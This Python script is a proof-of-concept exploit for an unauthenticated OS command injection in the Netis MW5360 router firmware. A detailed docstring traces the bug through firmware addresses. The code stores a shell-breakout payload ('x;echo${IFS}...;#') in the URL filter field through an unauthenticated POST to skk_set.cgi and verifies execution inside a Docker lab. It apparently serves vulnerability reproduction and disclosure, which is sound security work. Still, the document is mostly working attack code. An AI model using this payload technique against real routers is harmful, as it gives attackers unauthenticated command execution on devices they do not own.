#!/usr/bin/env python3
"""VULN-mw5360-44 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the URL filter rule field `url` (urlFilterList), executed by
cscripts filter.sh (CWE-78).

Chain:
  * unauthenticated POST /cgi-bin/skk_set.cgi with the skk_set table entry
    `urlFilterList` (setter table 0x43b2a0 entry 36: {name 0x428178
    "urlFilterList", h1=0, h2=0, w3=&ex_filter, w4=0}, w3 slot filled by an
    R_MIPS_REL32 relocation with the libapmib string "/bin/script/filter.sh").
    loop_set (0x4193b4) writes the URL filter record via setTblList ->
    loop_setTbl and then, because entry[2]==0 && entry[3]!=0, calls
    shell_exec("/bin/script/filter.sh") (0x419734 -> 0x429c70 PLT thunk).
    The second skk_set field group `url_filter_arg_set` (entry 35, same
    w3=ex_filter) sets urlFilterEnabled / urlFilterMode and also triggers
    filter.sh.
  * /bin/script/filter.sh is a symlink to the vendor ELF /bin/script/cscripts
    (MIPS32-LE, uClibc, 173 KB). Invoked as filter.sh it runs setUrlFilter
    (0x4079d0):
        apmib_get(0x1c3, &urlFilterEnabled);  // 0x407a34
        apmib_get(0x1c4, &urlFilterMode);     // 0x407a48
        apmib_get(0x1c5, &urlFilterNum);      // 0x407a5c
        for (i = 1; i <= urlFilterNum; i++) {
            memset(rec, 0, 0xa7); rec[0] = i;
            apmib_get(0x81c6, rec);           // urlFilterList record i
            build_time_str(rec + 0xa3, tbuf); // 0x411d6c
            build_day_str(rec[0xa0], dbuf);   // 0x411efc
            for (j = 0; j < 2; j++)
                RunSystemCmd("%s -A %s -m url --urlstr %s %s %s -j %s",
                             prog[j], "URLFILTER", rec + 0x21, tbuf, dbuf,
                             rule[rec[0x20]]);     // 0x407c60, filter.c 0xe1
        }

    The `url` string at record offset 0x21 is pasted unquoted into the
    format string handed to /bin/sh by RunSystemCmd (system()).  prog[] is
    {"iptables", "ip6tables"} (0x43b428), rule[] is {"DROP", "ACCEPT"}
    (0x43b420).

  * the record is written by the same unauthenticated skk_set request:
    `urlFilterList=add` with `url=<base64>`, `day`, `time`, `comment`.
    loop_setTbl (0x41552c) Base64decodes `url` (type 0x10) and strcpy's it
    into the record (no character filtering).

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/filter.sh cannot
be executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt magic
requires 0), so the shell_exec call that urlFilterList/url_filter_arg_set
trigger fails with an exec-format error.  The PoC therefore invokes the same
vendor script directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 12 \
        /qemu-mipsel-static /bin/script/filter.sh

which is the same call loop_set (0x4193b4 -> shell_exec) makes.

Checks (all must hold for PASS):
  1. baseline: the marker file does not already contain this run's nonce;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign rule url=example.com -> ["SUCCESS"], filter.sh -> no nonce;
  4. control: payload stored in the URL filter record but filter.sh not run
     yet -> no nonce;
  4b. skk_get url_filter JSON shows "url":"<base64 payload>" (record really is
      urlFilterList record 2, urlFilterNum=2);
  5. trigger: url = x;echo${IFS}<nonce>>/tmp/r44;# stored via skk_set, then
     filter.sh runs -> /tmp/r44 contains the nonce.

Usage:
    python3 poc/vuln-mw5360-44-cmdinj-urlfilter-url.py --target http://127.0.0.1:56602
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-44-cmdinj-urlfilter-url.py --target 127.0.0.1 --port 56602
"""
import argparse
import base64
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
URLF_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=url_filter"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/r44"
SCRIPT = "/bin/script/filter.sh"
QEMU = "/qemu-mipsel-static"
BENIGN_URL = "example.com"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def b64(s):
    return base64.b64encode(s.encode()).decode()


def payload_for(n):
    """url field payload: break out of `iptables -A URLFILTER -m url --urlstr %s ...`."""
    return "x;echo${IFS}" + n + ">" + MARKER + ";#"


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_filter_sh(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "12",
                            QEMU, SCRIPT], capture_output=True, timeout=45)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def post_add(base, url_raw, comment=b"c"):
    body = urllib.parse.urlencode({
        "mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
        "urlFilterList": "add", "urlFilterList_set": "add",
        "url": b64(url_raw), "day": "1,2,3,4,5,6,7", "time": "0,0,23,59",
        "comment": b64(comment.decode()),
    }).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


def post_enable(base):
    body = urllib.parse.urlencode({
        "mode_name": "skk_set", "app": "url_filter", "wl_link": "0",
        "url_filter_arg_set": "1", "urlFilterEnabled": "1", "urlFilterMode": "0",
    }).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()
    dexe(container, "rm -f %s" % MARKER)

    # 1) baseline: marker must not already hold this run's nonce
    out = read_marker(container)
    checks.add("baseline: marker absent / does not contain this run's nonce",
               not (n and n in out), "marker=%s content=%r" % (MARKER, out.strip()[:60]))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign url example.com -> enable -> filter.sh -> no nonce
    st, body = post_add(base, BENIGN_URL)
    st2, body2 = post_enable(base)
    rc, sout = run_filter_sh(container)
    out = read_marker(container)
    checks.add("control: benign rule url=example.com -> SUCCESS, filter.sh writes no nonce",
               st == 200 and "SUCCESS" in body and st2 == 200 and "SUCCESS" in body2
               and not (n and n in out),
               "add HTTP %d %r enable HTTP %d %r marker=%r" % (
                   st, body.strip()[:30], st2, body2.strip()[:30], out.strip()[:40]))

    # 4) control: payload stored in the URL filter record but filter.sh not run yet
    pl = payload_for(n) if n else "x;echo${IFS}NO_NONCE>" + MARKER + ";#"
    if len(pl) > 120:
        print("[FAIL] payload too long for the url record field: %d" % len(pl))
        finish("FAIL", "payload too long: %d > 120" % len(pl))
    st, body = post_add(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but filter.sh not run -> no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4b) skk_get reflects the stored url (proves the rule really is urlFilterList #2)
    st, body = http_request(base + URLF_QUERY)
    checks.add("urlFilterList record url equals base64(payload) (skk_get)",
               ('"url":"' + b64(pl) + '"') in body,
               "HTTP %d payload_len=%d" % (st, len(pl)))

    # 5) trigger: run filter.sh -> iptables ... --urlstr <url> ... -> injected echo
    rc, sout = run_filter_sh(container)
    out = read_marker(container)
    print("filter.sh output tail: %r" % sout[-200:])
    checks.add("trigger: filter.sh ran the injected command - marker contains the nonce",
               bool(n) and n in out, "marker=%s content=%r" % (MARKER, out.strip()[:80]))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s urlFilterList=add&url=base64(payload) wrote urlFilterList record 2 url field "
          "(oid 0x81c6 rec+0x21); url_filter_arg_set=1 set urlFilterEnabled=1; loop_set -> "
          "shell_exec(\"/bin/script/filter.sh\"); cscripts setUrlFilter 0x4079d0 built "
          "'iptables -A URLFILTER -m url --urlstr %%s ... -j DROP' (fmt 0x423094, filter.c 0xe1) from it "
          "and ran it: marker %s contains the nonce; benign and no-trigger controls wrote no nonce; "
          "login_flag=0" % (SET_PATH, MARKER))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
